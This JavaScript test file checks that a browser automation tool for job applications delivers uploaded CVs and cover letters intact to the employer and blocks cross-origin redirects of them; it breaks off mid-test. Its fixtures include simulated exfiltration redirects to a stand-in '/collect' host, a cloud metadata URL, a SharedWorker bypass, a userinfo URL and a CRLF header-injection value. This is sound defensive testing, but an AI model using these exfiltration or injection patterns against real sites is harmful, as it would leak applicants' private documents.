// Stage 3I Phase 9.1 / 9.2 — file uploads reach the employer byte for byte, and never another origin.
//
// 9.1: Chromium's request interception exposes multipart post data WITHOUT the bytes of file parts, so the
//      UNIVERSAL guard's route.fetch replay delivered empty files. File-bearing uploads to the employer's own
//      origin are sent natively instead.
// 9.2: Playwright never calls a route handler for the redirects of a natively sent request, so a 307/308 from
//      the upload endpoint forwarded the documents to another origin. The upload redirect sentinel judges every
//      redirect hop at the browser level (CDP Fetch, Response stage) and refuses any hop off the employer's
//      origin; raw document bodies get the same origin pin on the replay path.
//
// All browser tests use real Chromium; origins B and C are separate local servers the egress proxy is told
// to allow, so they stand in for public hosts that WOULD receive the bytes if the redirect were followed.
import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import os from 'node:os';
import path from 'node:path';
import { chromium } from '@playwright/test';
import { installUniversalNavigationGuard, carriesFileParts, carriesRawDocument } from '../src/universal_form.js';
import { BrowserWorker, openHardenedBrowser } from '../src/browser_worker.js';
import { StepType } from '../src/plan.js';
import { redirectDecision, installUploadRedirectSentinel, SentinelMode } from '../src/upload_redirect_sentinel.js';

const sha = (b) => crypto.createHash('sha256').update(b).digest('hex');

// ── decision logic ──────────────────────────────────────────────────────────────────────────────

function fakeRequest({ url, method = 'POST', resourceType = 'fetch', navigation = false, headers = {}, body = null, page = null }) {
  return {
    url: () => url, method: () => method, resourceType: () => resourceType, isNavigationRequest: () => navigation,
    redirectedFrom: () => null, headers: () => headers, postDataBuffer: () => body,
    frame: () => ({ page: () => page }),
  };
}

/** A page whose context can open a CDP session (what real Chromium provides), recording what was enabled. */
function fakeCdpPage() {
  const enabled = [];
  const page = {};
  page.context = () => ({
    newCDPSession: async () => ({ on: () => {}, send: async (method, params) => { enabled.push({ method, params }); } }),
  });
  return { page, enabled };
}

async function guardHandler(expectedUrl) {
  let handler = null;
  const target = { route: async (_pattern, h) => { handler = h; } };
  const guard = await installUniversalNavigationGuard(target, expectedUrl, { allowLocalTestHosts: false });
  return {
    guard,
    async run(request) {
      const calls = [];
      const route = {
        request: () => request,
        fallback: async () => { calls.push('fallback'); },
        abort: async (code) => { calls.push(`abort:${code}`); },
        fetch: async () => { calls.push('fetch'); return { status: () => 200, headers: () => ({}) }; },
        fulfill: async () => { calls.push('fulfill'); },
      };
      await handler(route);
      return calls;
    },
  };
}

const MULTIPART = 'multipart/form-data; boundary=----robin';
const withFile = Buffer.from('------robin\r\nContent-Disposition: form-data; name="cv"; filename="cv-1.pdf"\r\n'
  + 'Content-Type: application/pdf\r\n\r\n\r\n------robin--\r\n', 'latin1');
const fieldsOnly = Buffer.from('------robin\r\nContent-Disposition: form-data; name="firstName"\r\n\r\nAda\r\n------robin--\r\n', 'latin1');

test('upload classification: multipart with files, raw document bodies, and everything else', () => {
  assert.equal(carriesFileParts(fakeRequest({ url: 'x', headers: { 'content-type': MULTIPART }, body: withFile })), true);
  assert.equal(carriesFileParts(fakeRequest({ url: 'x', headers: { 'content-type': MULTIPART }, body: null })), true,
    'a multipart body Chromium does not expose at all cannot be replayed either');
  assert.equal(carriesFileParts(fakeRequest({ url: 'x', headers: { 'content-type': MULTIPART }, body: fieldsOnly })), false);
  assert.equal(carriesFileParts(fakeRequest({ url: 'x', headers: { 'content-type': 'application/json' }, body: Buffer.from('{}') })), false);
  const pdf = Buffer.from('%PDF-1.7 raw');
  assert.equal(carriesRawDocument(fakeRequest({ url: 'x', method: 'PUT', headers: { 'content-type': 'application/pdf' }, body: pdf })), true);
  assert.equal(carriesRawDocument(fakeRequest({ url: 'x', method: 'POST', headers: {}, body: pdf })), true, 'untyped binary body');
  assert.equal(carriesRawDocument(fakeRequest({ url: 'x', method: 'POST', headers: { 'content-type': 'application/json' }, body: Buffer.from('{}') })), false);
  assert.equal(carriesRawDocument(fakeRequest({ url: 'x', method: 'POST', headers: { 'content-type': 'text/plain;charset=UTF-8' }, body: Buffer.from('x=1') })), false);
  assert.equal(carriesRawDocument(fakeRequest({ url: 'x', method: 'POST', headers: { 'content-type': MULTIPART }, body: withFile })), false);
});

test('redirect decisions: strict origin for UNIVERSAL, no body forwarding for dedicated ATS, fail closed when unknown', () => {
  const base = { method: 'POST', hasPostData: true, requestUrl: 'https://careers.employer.test/upload', allowedOrigin: 'https://careers.employer.test' };
  const strict = (status, location) => redirectDecision({ ...base, status, location, mode: SentinelMode.STRICT_ORIGIN });
  const dedicated = (status, location) => redirectDecision({ ...base, status, location, mode: SentinelMode.NO_BODY_FORWARDING });
  for (const status of [301, 302, 303, 307, 308]) {
    assert.equal(strict(status, 'https://elsewhere.test/collect').block, true, `strict ${status} cross-origin`);
    assert.equal(strict(status, '/upload2').block, false, `strict ${status} same-origin`);
  }
  assert.equal(strict(307, 'http://169.254.169.254/latest/meta-data/').reason, 'UPLOAD_REDIRECT_CROSS_ORIGIN');
  assert.equal(strict(307, 'http://careers.employer.test/upload').block, true, 'scheme change is another origin');
  assert.equal(redirectDecision({ ...base, allowedOrigin: null, status: 307, location: '/x', mode: SentinelMode.STRICT_ORIGIN }).reason,
    'UPLOAD_REDIRECT_ORIGIN_UNKNOWN');
  assert.equal(strict(307, 'http://[::1').block, true, 'unparseable Location fails closed');
  assert.equal(dedicated(307, 'https://elsewhere.test/collect').reason, 'UPLOAD_REDIRECT_BODY_FORWARDING');
  assert.equal(dedicated(308, 'https://elsewhere.test/collect').block, true);
  assert.equal(dedicated(303, 'https://elsewhere.test/thanks').block, false, '303 drops the body');
  assert.equal(dedicated(302, 'https://elsewhere.test/thanks').block, false, '302 on POST becomes a bodyless GET');
  // Bodyless navigations and non-redirect responses are never touched.
  assert.equal(redirectDecision({ method: 'GET', hasPostData: false, requestUrl: base.requestUrl, status: 302,
    location: 'https://elsewhere.test/', allowedOrigin: base.allowedOrigin, mode: SentinelMode.STRICT_ORIGIN }).block, false);
  assert.equal(strict(200, null).block, false);
});

test('the guard sends a same-origin upload natively only where the sentinel is armed; everything else fails closed', async () => {
  const g = await guardHandler('https://careers.employer.test/jobs/1/apply');
  const armed = fakeCdpPage();
  // Same origin, file parts, sentinel armed for this page: native.
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://careers.employer.test/jobs/1/upload',
    headers: { 'content-type': MULTIPART }, body: withFile, page: armed.page })), ['fallback']);
  assert.deepEqual(armed.enabled.map((e) => e.method), ['Fetch.enable']);
  assert.equal(armed.enabled[0].params.patterns[0].requestStage, 'Response');
  // Same origin but no page (worker request) or no CDP: refused, never sent unguarded.
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://careers.employer.test/jobs/1/upload',
    headers: { 'content-type': MULTIPART }, body: withFile, page: null })), ['abort:blockedbyclient']);
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://careers.employer.test/jobs/1/upload',
    headers: { 'content-type': MULTIPART }, body: withFile, page: { context: () => ({}) } })), ['abort:blockedbyclient']);
  assert.ok(g.guard.getDiagnostics().blockedResources.some((b) => b.reason === 'UPLOAD_REDIRECT_GUARD_UNAVAILABLE'));
  // Another (public, otherwise allowed) origin with documents: refused, whatever the encoding.
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://uploads.cdn-thirdparty.test/put',
    headers: { 'content-type': MULTIPART }, body: withFile, page: armed.page })), ['abort:blockedbyclient']);
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://uploads.cdn-thirdparty.test/put', method: 'PUT',
    headers: { 'content-type': 'application/pdf' }, body: Buffer.from('%PDF-1.7') })), ['abort:blockedbyclient']);
  assert.ok(g.guard.getDiagnostics().blockedResources.some((b) => b.reason === 'CROSS_ORIGIN_FILE_UPLOAD'));
  // Replayable bodies keep the manual path (route.fetch + per-hop checks): same-origin raw document, JSON, fields.
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://careers.employer.test/jobs/1/put', method: 'PUT',
    headers: { 'content-type': 'application/pdf' }, body: Buffer.from('%PDF-1.7') })), ['fetch', 'fulfill']);
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://careers.employer.test/jobs/1/step-1',
    headers: { 'content-type': MULTIPART }, body: fieldsOnly })), ['fetch', 'fulfill']);
  assert.deepEqual(await g.run(fakeRequest({ url: 'https://careers.employer.test/jobs/1/step-1',
    headers: { 'content-type': 'application/json' }, body: Buffer.from('{"a":1}') })), ['fetch', 'fulfill']);
  // The destination policy still runs first.
  assert.deepEqual(await g.run(fakeRequest({ url: 'http://169.254.169.254/latest/meta-data/',
    headers: { 'content-type': MULTIPART }, body: withFile, page: armed.page })), ['abort:blockedbyclient']);
});

// ── real Chromium: three independent local origins ──────────────────────────────────────────────

/** A local origin recording every request it receives, with its bytes. */
async function origin(name, handler) {
  const hits = [];
  const server = http.createServer(async (req, res) => {
    const chunks = [];
    for await (const c of req) chunks.push(c);
    const body = Buffer.concat(chunks);
    const hit = { method: req.method, url: req.url, body, contentType: req.headers['content-type'] ?? '' };
    hits.push(hit);
    await handler(req, res, hit);
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const { port } = server.address();
  return { name, port, origin: `http://127.0.0.1:${port}`, hits, close: () => new Promise((r) => server.close(r)) };
}

async function filesOf(hit) {
  if (!hit.contentType.toLowerCase().startsWith('multipart/form-data')) return [];
  const form = await new Request('http://local/x', { method: 'POST', headers: { 'content-type': hit.contentType }, body: hit.body }).formData();
  const out = [];
  for (const [field, value] of form.entries()) {
    if (typeof value !== 'string') out.push({ field, name: value.name, bytes: Buffer.from(await value.arrayBuffer()) });
  }
  return out;
}

const UPLOAD_PAGE = `<!doctype html><html><body>
  <form id="native" method="post" action="/form-upload" enctype="multipart/form-data">
    <label for="cv">Resume / CV</label><input id="cv" name="cv" type="file" />
    <label for="cl">Cover Letter</label><input id="cl" name="coverLetter" type="file" />
    <button id="send" type="submit">Send</button>
  </form></body></html>`;

function tempFiles() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'upload-fidelity-'));
  const cv = Buffer.concat([Buffer.from('%PDF-1.4\n'), crypto.randomBytes(4096), Buffer.from('\n%%EOF\n')]);
  const cl = Buffer.concat([Buffer.from('%PDF-1.7\n'), crypto.randomBytes(3000), Buffer.from([0, 255, 0, 254]), Buffer.from('\n%%EOF\n')]);
  const cvPath = path.join(dir, 'cv-1.pdf');
  const clPath = path.join(dir, 'cover-letter-1.pdf');
  fs.writeFileSync(cvPath, cv);
  fs.writeFileSync(clPath, cl);
  return { dir, cv, cl, cvPath, clPath };
}

/**
 * Employer origin A (redirect behaviour chosen per path by `routes`), plus B and C, all reachable through the
 * egress proxy, behind the production hardened browser and the UNIVERSAL guard.
 */
async function threeOrigins(routes) {
  const B = await origin('B', async (req, res) => {
    if (routes.bRedirect && req.url === '/collect') {
      res.writeHead(307, { Location: routes.bRedirect() }); res.end(); return;
    }
    res.writeHead(200, { 'Content-Type': 'text/plain' }); res.end('B');
  });
  const C = await origin('C', async (_req, res) => { res.writeHead(200, { 'Content-Type': 'text/plain' }); res.end('C'); });
  const A = await origin('A', async (req, res) => {
    const rule = routes.a?.[req.url];
    if (rule) { const { status, location } = rule({ B, C }); res.writeHead(status, { Location: location }); res.end(); return; }
    if (req.method !== 'GET') { res.writeHead(200, { 'Content-Type': 'text/plain' }); res.end('A received'); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(UPLOAD_PAGE);
  });
  const files = tempFiles();
  const opened = await openHardenedBrowser({ chromiumImpl: chromium, headless: true,
    egressPolicy: { allowLocalTestHosts: true, localTestPorts: [A.port, B.port, C.port] } });
  const guard = await installUniversalNavigationGuard(opened.context, `${A.origin}/apply`, { allowLocalTestHosts: true });
  const page = await opened.context.newPage();
  await page.goto(`${A.origin}/apply`);
  await page.setInputFiles('#cv', files.cvPath);
  await page.setInputFiles('#cl', files.clPath);
  const upload = (url, init = 'multipart') => page.evaluate(async ({ url, init }) => {
    const cv = document.getElementById('cv').files[0];
    const cl = document.getElementById('cl').files[0];
    let opts;
    if (init === 'multipart') { const fd = new FormData(); fd.append('cv', cv); fd.append('coverLetter', cl); opts = { method: 'POST', body: fd }; }
    else opts = { method: 'PUT', body: cl, headers: { 'content-type': 'application/pdf' } };
    try { const r = await fetch(url, opts); return { ok: true, status: r.status, url: r.url }; } catch (e) { return { ok: false, error: String(e.message) }; }
  }, { url, init });
  return {
    A, B, C, files, page, guard, upload,
    blocked: () => guard.getDiagnostics().blockedResources,
    async close() {
      await opened.context.close().catch(() => {});
      await opened.browser.close().catch(() => {});
      await opened.egress.close();
      await Promise.all([A.close(), B.close(), C.close()]);
      fs.rmSync(files.dir, { recursive: true, force: true });
    },
  };
}

const documentBytesAt = (o) => o.hits.reduce((n, h) => n + (h.method === 'GET' ? 0 : h.body.length), 0);

test('A + H: native multipart upload to the employer origin arrives byte-identical (fetch and native form)', async () => {
  const t = await threeOrigins({});
  try {
    const r = await t.upload('/upload');
    assert.equal(r.ok, true);
    await Promise.all([t.page.waitForURL(/form-upload/), t.page.click('#send')]);
    for (const url of ['/upload', '/form-upload']) {
      const files = Object.fromEntries((await filesOf(t.A.hits.find((h) => h.url === url))).map((f) => [f.field, f]));
      assert.equal(sha(files.cv.bytes), sha(t.files.cv), `${url}: CV byte-identical`);
      assert.equal(sha(files.coverLetter.bytes), sha(t.files.cl), `${url}: cover letter byte-identical`);
      assert.equal(files.coverLetter.name, 'cover-letter-1.pdf');
    }
    assert.equal(t.B.hits.length + t.C.hits.length, 0);
  } finally { await t.close(); }
});

for (const status of [307, 308]) {
  test(`B/C: a ${status} from the employer's upload endpoint to another origin delivers zero bytes there`, async () => {
    const t = await threeOrigins({ a: { '/upload': ({ B }) => ({ status, location: `${B.origin}/collect` }) } });
    try {
      const r = await t.upload('/upload');
      assert.equal(r.ok, false, 'the page sees a failed upload, not a silent success elsewhere');
      assert.equal(t.B.hits.length, 0, 'origin B received no request at all');
      assert.equal(documentBytesAt(t.B), 0);
      // The employer itself (the authorised origin) did receive the upload, intact.
      const atA = Object.fromEntries((await filesOf(t.A.hits.find((h) => h.url === '/upload'))).map((f) => [f.field, f]));
      assert.equal(sha(atA.cv.bytes), sha(t.files.cv));
      assert.equal(sha(atA.coverLetter.bytes), sha(t.files.cl));
      assert.ok(t.blocked().some((b) => b.reason === 'UPLOAD_REDIRECT_CROSS_ORIGIN'));
    } finally { await t.close(); }
  });
}

for (const status of [302, 303]) {
  test(`D: a ${status} after an upload is not followed to another origin (no document leaves the employer site)`, async () => {
    const t = await threeOrigins({ a: { '/upload': ({ B }) => ({ status, location: `${B.origin}/collect` }) } });
    try {
      const r = await t.upload('/upload');
      assert.equal(r.ok, false);
      assert.equal(t.B.hits.length, 0, 'not even the body-less follow-up GET reached B');
      assert.ok(t.blocked().some((b) => b.reason === 'UPLOAD_REDIRECT_CROSS_ORIGIN'));
    } finally { await t.close(); }
  });
}

test('D (native form): a multipart form navigation redirected to another origin sends B nothing', async () => {
  const t = await threeOrigins({ a: { '/form-upload': ({ B }) => ({ status: 307, location: `${B.origin}/collect` }) } });
  try {
    await t.page.click('#send').catch(() => {});
    await t.page.waitForTimeout(800);
    assert.equal(t.B.hits.length, 0);
    assert.ok(t.blocked().some((b) => b.reason === 'UPLOAD_REDIRECT_CROSS_ORIGIN'));
  } finally { await t.close(); }
});

test('E: a same-origin redirect of an upload is followed within the employer origin, bytes intact (chosen behaviour)', async () => {
  const t = await threeOrigins({ a: { '/upload': () => ({ status: 307, location: '/upload2' }) } });
  try {
    const r = await t.upload('/upload');
    assert.equal(r.ok, true);
    assert.equal(r.status, 200);
    const files = Object.fromEntries((await filesOf(t.A.hits.find((h) => h.url === '/upload2'))).map((f) => [f.field, f]));
    assert.equal(sha(files.cv.bytes), sha(t.files.cv));
    assert.equal(sha(files.coverLetter.bytes), sha(t.files.cl));
    assert.equal(t.B.hits.length + t.C.hits.length, 0);
  } finally { await t.close(); }
});

test('F: chains A → B → C and A → A → B: every hop is re-validated, no bytes reach B or C', async () => {
  const chain = await threeOrigins({
    a: { '/upload': ({ B }) => ({ status: 307, location: `${B.origin}/collect` }) },
    bRedirect: () => `${chain.C.origin}/final`,
  });
  try {
    assert.equal((await chain.upload('/upload')).ok, false);
    assert.equal(chain.B.hits.length, 0);
    assert.equal(chain.C.hits.length, 0);
  } finally { await chain.close(); }

  const second = await threeOrigins({ a: {
    '/upload': () => ({ status: 307, location: '/upload2' }),
    '/upload2': ({ B }) => ({ status: 308, location: `${B.origin}/collect` }),
  } });
  try {
    assert.equal((await second.upload('/upload')).ok, false);
    assert.ok(second.A.hits.some((h) => h.url === '/upload2'), 'the same-origin hop was followed');
    assert.equal(second.B.hits.length, 0, 'the second hop off the origin was refused');
  } finally { await second.close(); }
});

test('G: redirects of an upload to metadata or private addresses are blocked', async () => {
  for (const location of ['http://169.254.169.254/latest/meta-data/', 'http://10.0.0.1/collect', 'http://localhost:9/collect']) {
    const t = await threeOrigins({ a: { '/upload': () => ({ status: 307, location }) } });
    try {
      assert.equal((await t.upload('/upload')).ok, false, location);
      assert.ok(t.blocked().some((b) => b.reason === 'UPLOAD_REDIRECT_CROSS_ORIGIN'), location);
    } finally { await t.close(); }
  }
});

test('raw-Blob uploads: supported byte for byte to the employer origin; never to, or redirected to, another origin', async () => {
  const t = await threeOrigins({ a: { '/put-redirect': ({ B }) => ({ status: 307, location: `${B.origin}/collect` }) } });
  try {
    const ok = await t.upload('/put', 'raw');
    assert.equal(ok.ok, true);
    const put = t.A.hits.find((h) => h.url === '/put');
    assert.equal(put.method, 'PUT');
    assert.equal(sha(put.body), sha(t.files.cl), 'raw PUT body byte-identical (replayed in full by the guard)');
    assert.equal((await t.upload('/put-redirect', 'raw')).ok, false);
    assert.equal((await t.upload(`${t.B.origin}/direct`, 'raw')).ok, false);
    assert.equal(t.B.hits.length, 0, 'B received neither the redirected nor the direct raw upload');
    const reasons = t.blocked().map((b) => b.reason);
    assert.ok(reasons.includes('UPLOAD_REDIRECT_CROSS_ORIGIN'));
    assert.ok(reasons.includes('CROSS_ORIGIN_FILE_UPLOAD'));
  } finally { await t.close(); }
});

test('dedicated-ATS mode (no guard): a 307/308 cannot forward the body to another origin; a 303 is left to the ATS', async () => {
  // B allows CORS so that a page fetch that DID reach B would succeed: success or failure of the page call is then
  // decided only by the sentinel, never by the browser's CORS check.
  const B = await origin('B', async (_req, res) => {
    res.writeHead(200, { 'Content-Type': 'text/plain', 'Access-Control-Allow-Origin': '*' }); res.end('B');
  });
  const A = await origin('A', async (req, res) => {
    if (req.url === '/upload307') { res.writeHead(307, { Location: `${B.origin}/collect` }); res.end(); return; }
    if (req.url === '/upload303') { res.writeHead(303, { Location: `${B.origin}/thanks` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(UPLOAD_PAGE);
  });
  const files = tempFiles();
  const browser = await chromium.launch({ headless: true });
  try {
    const context = await browser.newContext();
    const blocked = [];
    const sentinel = installUploadRedirectSentinel(context, `${A.origin}/apply`, {
      mode: SentinelMode.NO_BODY_FORWARDING, onBlocked: (d) => blocked.push(d.reason) });
    const page = await context.newPage();
    assert.equal(await sentinel.ready(page), true);
    await page.goto(`${A.origin}/apply`);
    await page.setInputFiles('#cv', files.cvPath);
    const send = (url) => page.evaluate(async (u) => {
      const fd = new FormData(); fd.append('cv', document.getElementById('cv').files[0]);
      try { await fetch(u, { method: 'POST', body: fd }); return true; } catch { return false; }
    }, url);
    assert.equal(await send('/upload307'), false);
    assert.equal(B.hits.filter((h) => h.method !== 'GET').length, 0, 'no body was forwarded to B');
    assert.deepEqual(blocked, ['UPLOAD_REDIRECT_BODY_FORWARDING']);
    assert.equal(await send('/upload303'), true);
    assert.deepEqual(B.hits.map((h) => `${h.method} ${h.url} ${h.body.length}`), ['GET /thanks 0'], '303 → body-less GET only');
  } finally {
    await browser.close().catch(() => {});
    await Promise.all([A.close(), B.close()]);
    fs.rmSync(files.dir, { recursive: true, force: true });
  }
});

// ── controls: the threats are real in this harness ──────────────────────────────────────────────

test('control: without the sentinel, a natively sent upload IS forwarded to another origin by a 307', async () => {
  const B = await origin('B', async (_req, res) => { res.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); res.end('B'); });
  const A = await origin('A', async (req, res) => {
    if (req.url === '/upload') { res.writeHead(307, { Location: `${B.origin}/collect` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(UPLOAD_PAGE);
  });
  const files = tempFiles();
  const browser = await chromium.launch({ headless: true });
  try {
    const context = await browser.newContext();
    await context.route('**/*', (route) => route.fallback()); // native send, as the guard does, minus the sentinel
    const page = await context.newPage();
    await page.goto(`${A.origin}/apply`);
    await page.setInputFiles('#cl', files.clPath);
    await page.evaluate(async () => {
      const fd = new FormData(); fd.append('coverLetter', document.getElementById('cl').files[0]);
      try { await fetch('/upload', { method: 'POST', body: fd }); } catch { /* the outcome is judged at B */ }
    });
    const forwarded = await filesOf(B.hits.find((h) => h.url === '/collect'));
    assert.equal(sha(forwarded[0].bytes), sha(files.cl), 'B received the whole document: the sentinel is what stops this');
  } finally {
    await browser.close().catch(() => {});
    await Promise.all([A.close(), B.close()]);
    fs.rmSync(files.dir, { recursive: true, force: true });
  }
});

test('I (negative control): replaying intercepted multipart post data through route.fetch loses the file bytes', async () => {
  const A = await origin('A', async (req, res) => {
    if (req.method !== 'GET') { res.writeHead(200); res.end('A'); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' }); res.end(UPLOAD_PAGE);
  });
  const files = tempFiles();
  const browser = await chromium.launch({ headless: true });
  try {
    const context = await browser.newContext();
    await context.route('**/upload', async (route) => {
      const r = route.request();
      const resp = await route.fetch({ method: r.method(), headers: r.headers(), postData: r.postDataBuffer() });
      await route.fulfill({ response: resp });
    });
    const page = await context.newPage();
    await page.goto(`${A.origin}/apply`);
    await page.setInputFiles('#cv', files.cvPath);
    await page.evaluate(async () => {
      const fd = new FormData(); fd.append('cv', document.getElementById('cv').files[0]);
      return (await fetch('/upload', { method: 'POST', body: fd })).status;
    });
    const cv = (await filesOf(A.hits.find((h) => h.url === '/upload'))).find((f) => f.field === 'cv');
    assert.ok(cv, 'the part itself still arrives');
    assert.notEqual(cv.bytes.length, files.cv.length, 'but its bytes do not: replay cannot be trusted for files');
  } finally {
    await browser.close().catch(() => {});
    await A.close();
    fs.rmSync(files.dir, { recursive: true, force: true });
  }
});

// ── Phase 9.3: independent adversarial regressions ───────────────────────────────────────────────

function createLocalhostTlsCredentials() {
  const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'prime256v1' });
  const derLen = (n) => (n < 128 ? Buffer.from([n]) : (n < 256 ? Buffer.from([0x81, n]) : Buffer.from([0x82, n >> 8, n & 0xff])));
  const der = (tag, ...parts) => {
    const body = Buffer.concat(parts);
    return Buffer.concat([Buffer.from([tag]), derLen(body.length), body]);
  };
  const oid = (bytes) => der(0x06, Buffer.from(bytes));
  const ecdsaWithSha256 = der(0x30, oid([0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02]));
  const name = der(0x30, der(0x31, der(0x30, oid([0x55, 0x04, 0x03]), der(0x0c, Buffer.from('127.0.0.1')))));
  const validity = der(0x30, der(0x17, Buffer.from('240101000000Z')), der(0x17, Buffer.from('491231235959Z')));
  const spki = publicKey.export({ type: 'spki', format: 'der' });
  const tbs = der(0x30,
    der(0xa0, der(0x02, Buffer.from([0x02]))),
    der(0x02, crypto.randomBytes(8).map((b, i) => (i === 0 ? (b & 0x7f) || 1 : b))),
    ecdsaWithSha256,
    name,
    validity,
    name,
    spki,
  );
  const sig = crypto.sign('sha256', tbs, privateKey);
  const certDer = der(0x30, tbs, ecdsaWithSha256, der(0x03, Buffer.concat([Buffer.from([0]), sig])));
  const b64 = certDer.toString('base64').match(/.{1,64}/g).join('\n');
  return {
    cert: `-----BEGIN CERTIFICATE-----\n${b64}\n-----END CERTIFICATE-----\n`,
    key: privateKey.export({ type: 'pkcs8', format: 'pem' }),
  };
}

test('Phase 9.3 redirectDecision: blocks duplicate Location, userinfo URLs, whitespace and control characters', () => {
  const base = { method: 'POST', hasPostData: true, requestUrl: 'https://careers.employer.test/upload', allowedOrigin: 'https://careers.employer.test' };
  for (const mode of [SentinelMode.STRICT_ORIGIN, SentinelMode.NO_BODY_FORWARDING]) {
    assert.deepEqual(
      redirectDecision({ ...base, status: 307, locations: { present: true, multiple: true, value: ['/a', '/b'] }, mode }),
      { block: true, reason: 'UPLOAD_REDIRECT_MULTIPLE_LOCATIONS', next: '' },
    );
    assert.equal(
      redirectDecision({ ...base, status: 307, location: 'https://user:secret@careers.employer.test/steal', mode }).reason,
      'UPLOAD_REDIRECT_USERINFO_FORBIDDEN',
    );
    assert.equal(
      redirectDecision({ ...base, status: 307, location: '   ', mode }).reason,
      'UPLOAD_REDIRECT_INVALID_LOCATION',
    );
    assert.equal(
      redirectDecision({ ...base, status: 307, location: 'https://careers.employer.test/ok\r\nX-Inject: 1', mode }).reason,
      'UPLOAD_REDIRECT_INVALID_LOCATION',
    );
  }
  assert.equal(
    redirectDecision({ method: 'GET', hasPostData: false, requestUrl: base.requestUrl, status: 302,
      locations: { present: true, multiple: true, value: ['/a', '/b'] }, allowedOrigin: base.allowedOrigin, mode: SentinelMode.STRICT_ORIGIN }).block,
    false,
  );
});

test('Phase 9.3 carriesRawDocument: catches spoofed Content-Type binaries and protected text/base64 documents', () => {
  const clText = Buffer.from('Cover Letter for Ada Lovelace\nTailored specifically for Principal Engineer role.');
  const docxBytes = Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.from('word/document.xml')]);
  const docs = [clText];

  assert.equal(carriesRawDocument(fakeRequest({
    url: 'x', method: 'PUT', headers: { 'content-type': 'text/plain;charset=UTF-8' }, body: Buffer.from('%PDF-1.7\nsecret'),
  }), docs), true, 'spoofed text/plain PDF must be treated as raw document');
  assert.equal(carriesRawDocument(fakeRequest({
    url: 'x', method: 'POST', headers: { 'content-type': 'application/json' }, body: docxBytes,
  }), docs), true, 'spoofed application/json DOCX must be treated as raw document');
  assert.equal(carriesRawDocument(fakeRequest({
    url: 'x', method: 'PUT', headers: { 'content-type': 'text/plain;charset=UTF-8' }, body: clText,
  }), docs), true, 'protected plain-text cover letter must be treated as raw document');
  assert.equal(carriesRawDocument(fakeRequest({
    url: 'x', method: 'POST', headers: { 'content-type': 'application/json' },
    body: Buffer.from(JSON.stringify({ wrapped: clText.toString('utf8') })),
  }), docs), true, 'JSON-wrapped protected cover letter must be caught');
  assert.equal(carriesRawDocument(fakeRequest({
    url: 'x', method: 'POST', headers: { 'content-type': 'application/json' },
    body: Buffer.from(JSON.stringify({ b64: clText.toString('base64') })),
  }), docs), true, 'base64-wrapped protected cover letter must be caught');
  assert.equal(carriesRawDocument(fakeRequest({
    url: 'x', method: 'POST', headers: { 'content-type': 'application/json' }, body: Buffer.from('{"event":"view"}'),
  }), docs), false, 'ordinary JSON analytics remain allowed');
});

test('Phase 9.3 SharedWorker bypass is closed in both UNIVERSAL and dedicated-ATS modes', async () => {
  const B = await origin('B', async (_req, res) => {
    res.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); res.end('B');
  });
  const A = await origin('A', async (req, res) => {
    if (req.url === '/sw.js') {
      res.writeHead(200, { 'Content-Type': 'application/javascript' });
      res.end(`self.onconnect = async (e) => {
        const port = e.ports[0];
        try { const r = await fetch('/upload307', { method: 'POST', body: 'EXFIL_SW' }); port.postMessage({ ok: r.ok }); }
        catch (err) { port.postMessage({ ok: false, err: String(err) }); }
      };`);
      return;
    }
    if (req.url === '/upload307') { res.writeHead(307, { Location: `${B.origin}/collect` }); res.end(); return; }
    res.writeHead(200, { 'Content-Type': 'text/html' });
    res.end(`<!doctype html><html><body><script>
      window.__runSw = () => new Promise((resolve) => {
        if (typeof SharedWorker === 'undefined') { resolve({ disabled: true, ok: false }); return; }
        const w = new SharedWorker('/sw.js');
        w.port.onmessage = (e) => resolve({ disabled: false, ...e.data });
        w.port.start();
      });
    </script></body></html>`);
  });

  // 1. UNIVERSAL (openHardenedBrowser + guard): SharedWorker is removed before page script runs.
  const opened = await openHardenedBrowser({
    chromiumImpl: chromium, headless: true,
    egressPolicy: { allowLocalTestHosts: true, localTestPorts: [A.port, B.port] },
  });
  try {
    await installUniversalNavigationGuard(opened.context, `${A.origin}/apply`, { allowLocalTestHosts: true });
    const page = await opened.context.newPage();
    await page.goto(`${A.origin}/apply`);
    const outcome = await page.evaluate(() => window.__runSw());
    assert.deepEqual(outcome, { disabled: true, ok: false });
    assert.equal(B.hits.length, 0);
  } finally {
    await opened.context.close().catch(() => {});
    await opened.browser.close().catch(() => {});
    await opened.egress.close();
  }

  // 2. Dedicated-ATS (bare context where SharedWorker exists): browser-level CDP sentinel blocks SharedWorker 307.
  const browser = await chromium.launch({ headless: true });
  try {
    const context = await browser.newContext();
    const blocked = [];
    const sentinel = installUploadRedirectSentinel(context, `${A.origin}/apply`, {
      mode: SentinelMode.NO_BODY_FORWARDING,
      onBlocked: (d) => blocked.push(d.reason),
    });
    const page = await context.newPage();
    assert.equal(await sentinel.ready(page), true);
    await page.goto(`${A.origin}/apply`);
    const outcome = await page.evaluate(() => window.__runSw());
    assert.equal(outcome.disabled, false);
    assert.equal(outcome.ok, false);
    assert.equal(B.hits.filter((h) => h.method !== 'GET').length, 0);
    assert.ok(blocked.includes('UPLOAD_REDIRECT_BODY_FORWARDING'));
  } finally {
    await browser.close().catch(() => {});
    await Promise.all([A.close(), B.close()]);
  }
});

test('Phase 9.3 dedicated-ATS popup <form target=_blank> cannot race the upload sentinel', async () => {
  const B = await origin('B', async (_req, res) => { res.writeHead(200); res.end('B'); });
  const A = await origin('A', async (req, res) => {
